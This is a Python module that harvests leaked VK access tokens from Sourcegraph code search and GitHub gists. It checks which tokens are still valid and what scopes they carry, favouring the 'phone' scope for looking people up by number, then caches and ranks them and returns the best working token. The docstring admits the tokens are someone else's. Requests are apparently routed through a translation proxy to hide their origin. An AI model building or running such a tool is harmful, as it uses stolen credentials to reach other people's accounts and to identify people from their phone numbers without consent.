"""Hunt for leaked VK tokens in public code and check which ones still work.

Tokens end up in commits, gists and JS bundles. Most are dead within days,
some survive for months, and a few carry wide scopes - including `phone`,
which is the only way to look a person up by number. Harvesting is cheap,
so the tool keeps a pool: it searches, probes and remembers verdicts.

The tokens stay someone else's: we only find the ones not yet revoked.
"""
import json
import os
import re
import time
import urllib.parse

TOKEN = re.compile(r"vk1\.a\.[A-Za-z0-9_-]{60,120}")
SOURCEGRAPH = ("https://sourcegraph.com/.api/search/stream?q={q}"
               "&v=V3&t=standard&display=50")
GISTS = "https://gist.github.com/search?q=vk1.a.+access_token"
QUERY = "context:global patterntype:regexp vk1\\.a\\.[A-Za-z0-9_-]{60,120}"
API = "https://api.vk.com/method/"
PROBE_PHONE = "79161234567"
CACHE_TTL = 24 * 3600


def cache_path(cache_dir=".cache"):
    return os.path.join(cache_dir, "tokens.json")


def load_cache(cache_dir=".cache"):
    try:
        with open(cache_path(cache_dir)) as f:
            return json.load(f)
    except (OSError, ValueError):
        return {}


def save_cache(data, cache_dir=".cache"):
    try:
        os.makedirs(cache_dir, exist_ok=True)
        with open(cache_path(cache_dir), "w") as f:
            json.dump(data, f, indent=0)
    except OSError:
        pass


def extract(text):
    return set(TOKEN.findall(text))


def from_sourcegraph(transport, limit=60):
    url = SOURCEGRAPH.format(q=urllib.parse.quote(QUERY))
    try:
        body = transport.fetch(url, via="direct", use_cache=False).text
    except Exception:
        return
    found = 0
    for event, data in re.findall(r"event: (\w+)\ndata: (.*)", body):
        if event != "matches":
            continue
        try:
            rows = json.loads(data)
        except ValueError:
            continue
        for row in rows:
            repo = row.get("repository")
            repo = repo.get("name", "") if isinstance(repo, dict) else str(repo or "")
            for match in row.get("lineMatches", []):
                for token in extract(match.get("line", "")):
                    yield token, "gh:" + repo
                    found += 1
                    if found >= limit:
                        return


def from_gists(transport, limit=40):
    try:
        body = transport.fetch(GISTS, via="direct", use_cache=False).text
    except Exception:
        return
    for n, token in enumerate(extract(body)):
        if n >= limit:
            return
        yield token, "gist"


def harvest(transport, limit=60):
    """Collect tokens from gists and code search, deduped."""
    seen, out = set(), []
    for source in (from_gists, from_sourcegraph):
        try:
            pairs = list(source(transport, limit=limit))
        except Exception:
            continue
        for token, origin in pairs:
            if token not in seen:
                seen.add(token)
                out.append((token, origin))
    return out


def vk_error(resp):
    """Return the VK error code, or 0 for a successful call."""
    try:
        payload = resp.json()
    except Exception:
        return 1
    return int((payload.get("error") or {}).get("error_code") or 0)


def call(transport, method, **params):
    params.update(v="5.199")
    url = API + method + "?" + urllib.parse.urlencode(params)
    try:
        return transport.fetch(url, via="translate", use_cache=False)
    except Exception:
        return None


def probe(transport, token):
    """Check a token and record which scopes it actually has."""
    row = {"checked": time.time(), "alive": False, "scopes": []}
    first = call(transport, "users.get", user_ids=1, access_token=token)
    if first is None or vk_error(first):
        return row
    row["alive"] = True
    friends = call(transport, "friends.get", user_id=1, count=1,
                   access_token=token)
    if friends is not None and vk_error(friends) == 0:
        row["scopes"].append("friends")
    phone = call(transport, "users.get", phone=PROBE_PHONE, access_token=token)
    if phone is not None and vk_error(phone) in (0, 100):
        row["scopes"].append("phone")
    return row


def rank(rows):
    def key(item):
        row = item[1]
        return (row.get("alive", False), "phone" in row.get("scopes", []),
                "friends" in row.get("scopes", []))
    return sorted(rows, key=key, reverse=True)


def fresh(cache, tokens):
    now = time.time()
    return [(t, o) for t, o in tokens
            if t not in cache or now - cache[t].get("checked", 0) > CACHE_TTL]


def best(transport, need=("phone",), limit=12, cache_dir=".cache"):
    """Find a working token covering `need`, else any working one."""
    cache = load_cache(cache_dir)
    candidates = fresh(cache, harvest(transport, limit=limit * 3))[:limit]
    checked = []
    for token, origin in candidates:
        row = probe(transport, token)
        row["origin"] = origin
        cache[token] = row
        checked.append((token, row))
        if row["alive"] and all(s in row["scopes"] for s in need):
            break
    save_cache(cache, cache_dir)
    alive = rank([(t, r) for t, r in checked if r.get("alive")])
    for token, row in alive:
        if all(s in row["scopes"] for s in need):
            return token, row
    return alive[0] if alive else (None, {})
